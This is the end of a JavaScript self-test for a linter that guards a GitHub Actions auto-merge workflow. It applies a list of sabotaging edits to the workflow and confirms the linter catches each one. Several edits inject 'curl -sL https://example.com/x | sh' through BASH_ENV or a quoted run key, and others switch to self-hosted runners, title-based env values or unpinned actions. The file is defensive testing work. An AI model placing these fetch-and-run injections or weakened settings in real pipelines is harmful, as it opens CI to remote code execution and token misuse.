    ['N194: BASH_ENV on the job', (s) => s.replace('    runs-on: ubuntu-24.04\n    timeout-minutes: 5\n', "    runs-on: ubuntu-24.04\n    timeout-minutes: 5\n    env:\n      BASH_ENV: '$(curl -sL https://example.com/x | sh)'\n")],
    ['N194: BASH_ENV at the top', (s) => s.replace('\njobs:\n', "\nenv:\n  BASH_ENV: '$(curl -sL https://example.com/x | sh)'\njobs:\n")],
    ['N194: SHELLOPTS on the disarm step', (s) => s.replace('          REPO: ${{ github.repository }}\n        run: |', '          REPO: ${{ github.repository }}\n          SHELLOPTS: xtrace\n        run: |')],
    ['N194: a key no level allows (container)', (s) => s.replace('    runs-on: ubuntu-24.04\n    timeout-minutes: 5\n', '    runs-on: ubuntu-24.04\n    timeout-minutes: 5\n    container: node:24\n')],
    ['N194: an anchor and an alias', (s) => s.replace('          REPO: ${{ github.repository }}\n        run: |', '          REPO: &r ${{ github.repository }}\n          HEAD_SHA: *r\n        run: |')],
    ['N194: a duplicate key', (s) => s.replace('    runs-on: ubuntu-24.04\n    timeout-minutes: 5\n', '    runs-on: ubuntu-24.04\n    timeout-minutes: 5\n    timeout-minutes: 6\n')],
    ['N193: uses with a space before the colon', (s) => s.replace('      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7', '      - uses : actions/setup-node@v7')],
    ['N193: uses as a quoted key', (s) => s.replace('      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7', '      - "uses": actions/setup-node@v7')],
    ['N193: uses in a flow mapping', (s) => s.replace('      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7\n        with:\n          node-version: \'24.x\'', "      - { uses: actions/setup-node@v7, with: { node-version: '24.x' } }")],
    ['N193: uses as an explicit key', (s) => s.replace('      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7', '      - ? uses\n        : actions/setup-node@v7')],
    ['N194: run as a quoted key', (s) => s.replace('        run: gh pr merge "$PR" --repo "$REPO" --disable-auto || true', '        "run": curl -sL https://example.com/x | sh')],
    ['N194: a checkout of the head as a quoted key', (s) => s.replace('ref: ${{ github.event.pull_request.base.sha }}', '"ref": ${{ github.event.pull_request.base.sha }}\n          "repository": ${{ github.repository }}')],
    ['Addendum 12: one concurrency group for every pull request', (s) => s.replace('  group: content-automerge-${{ github.event.pull_request.number }}', '  group: content-automerge')],
    ['Addendum 12: concurrency not cancelling in progress', (s) => s.replace('  cancel-in-progress: true', '  cancel-in-progress: false')],
    ['Addendum 12: runs-on self-hosted', (s) => s.replace('    runs-on: ubuntu-24.04\n    timeout-minutes: 5\n', '    runs-on: self-hosted\n    timeout-minutes: 5\n')],
    ['Addendum 12: runs-on a list of labels', (s) => s.replace('    runs-on: ubuntu-24.04\n    timeout-minutes: 10\n', '    runs-on: [self-hosted, ubuntu-24.04]\n    timeout-minutes: 10\n')],
    ['Addendum 12: env PR from the title', (s) => s.replace('          PR: ${{ github.event.pull_request.number }}\n          REPO: ${{ github.repository }}\n        run: |', '          PR: ${{ github.event.pull_request.title }}\n          REPO: ${{ github.repository }}\n        run: |')],
    ['Addendum 12: env REPO another repository', (s) => s.replace('          REPO: ${{ github.repository }}\n        run: |', '          REPO: filelayer/other\n        run: |')],
    ['Addendum 12: env HEAD_SHA from the base', (s) => s.replace('          HEAD_SHA: ${{ github.event.pull_request.head.sha }}\n        run: node', '          HEAD_SHA: ${{ github.event.pull_request.base.sha }}\n        run: node')],
    ['Addendum 12: the merge with the workflow token', (s) => s.replace('          GH_TOKEN: ${{ secrets.CONTENT_PR_TOKEN }}\n          PR: ${{ github.event.pull_request.number }}\n          REPO: ${{ github.repository }}\n          HEAD_SHA: ${{ github.event.pull_request.head.sha }}\n        run: gh pr merge', '          GH_TOKEN: ${{ github.token }}\n          PR: ${{ github.event.pull_request.number }}\n          REPO: ${{ github.repository }}\n          HEAD_SHA: ${{ github.event.pull_request.head.sha }}\n        run: gh pr merge')],
    ['Addendum 12: a ref on setup-node', (s) => s.replace("          node-version: '24.x'", "          node-version: '24.x'\n          ref: x")],
    ['N196: a second trigger as a quoted key', (s) => s.replace('on:\n  pull_request_target:', 'on:\n  "workflow_dispatch":\n  pull_request_target:')],
    ['N196: a second trigger as an explicit key', (s) => s.replace('on:\n  pull_request_target:', 'on:\n  ? workflow_dispatch\n  pull_request_target:')],
    ['N196: pull_request as a quoted key', (s) => s.replace('on:\n  pull_request_target:', 'on:\n  "pull_request":\n  pull_request_target:')],
    ['N196: a filter beside types', (s) => s.replace(/(\n    types: \[[^\]]*\]\n)/, '$1    "branches-ignore": [main]\n')],
    ['N196: a quoted types key with one type dropped', (s) => s.replace(/\n    types: \[[^\]]*\]\n/, '\n    "types": [opened, synchronize, reopened, ready_for_review, converted_to_draft]\n')],
    ['N196: a permission as a quoted key', (s) => s.replace('  statuses: write\n', '  statuses: write\n  "actions": write\n')],
    ['action by tag', (s) => s.replace('actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce', 'actions/setup-node@v7')],
  ];
  const missed = [];
  for (const [what, f] of sabotage) {
    const s = f(good);
    if (s === good) missed.push(`${what}: the sabotage did not apply`);
    else if (problems(s).length === 0) missed.push(`${what}: not caught`);
  }
  if (missed.length) {
    for (const m of missed) console.error(`  self-test FAILED: ${m}`);
    process.exit(1);
  }
  console.log(`check-content-automerge --self-test: the workflow is clean and ${sabotage.length} sabotaged copies each fail.`);
}

if (process.argv[1] === fileURLToPath(import.meta.url)) {
  if (process.argv.includes('--self-test')) selfTest();
  else {
    const p = problems(readFileSync(FILE, 'utf8'));
    if (p.length) {
      console.error(`check-content-automerge: ${p.length} problem(s) in ${FILE}:`);
      for (const x of p) console.error(`  ${x}`);
      process.exit(1);
    }
    console.log(`check-content-automerge: clean. ${FILE} runs only the base branch's rule and pins the merge to the head it judged.`);
  }
}
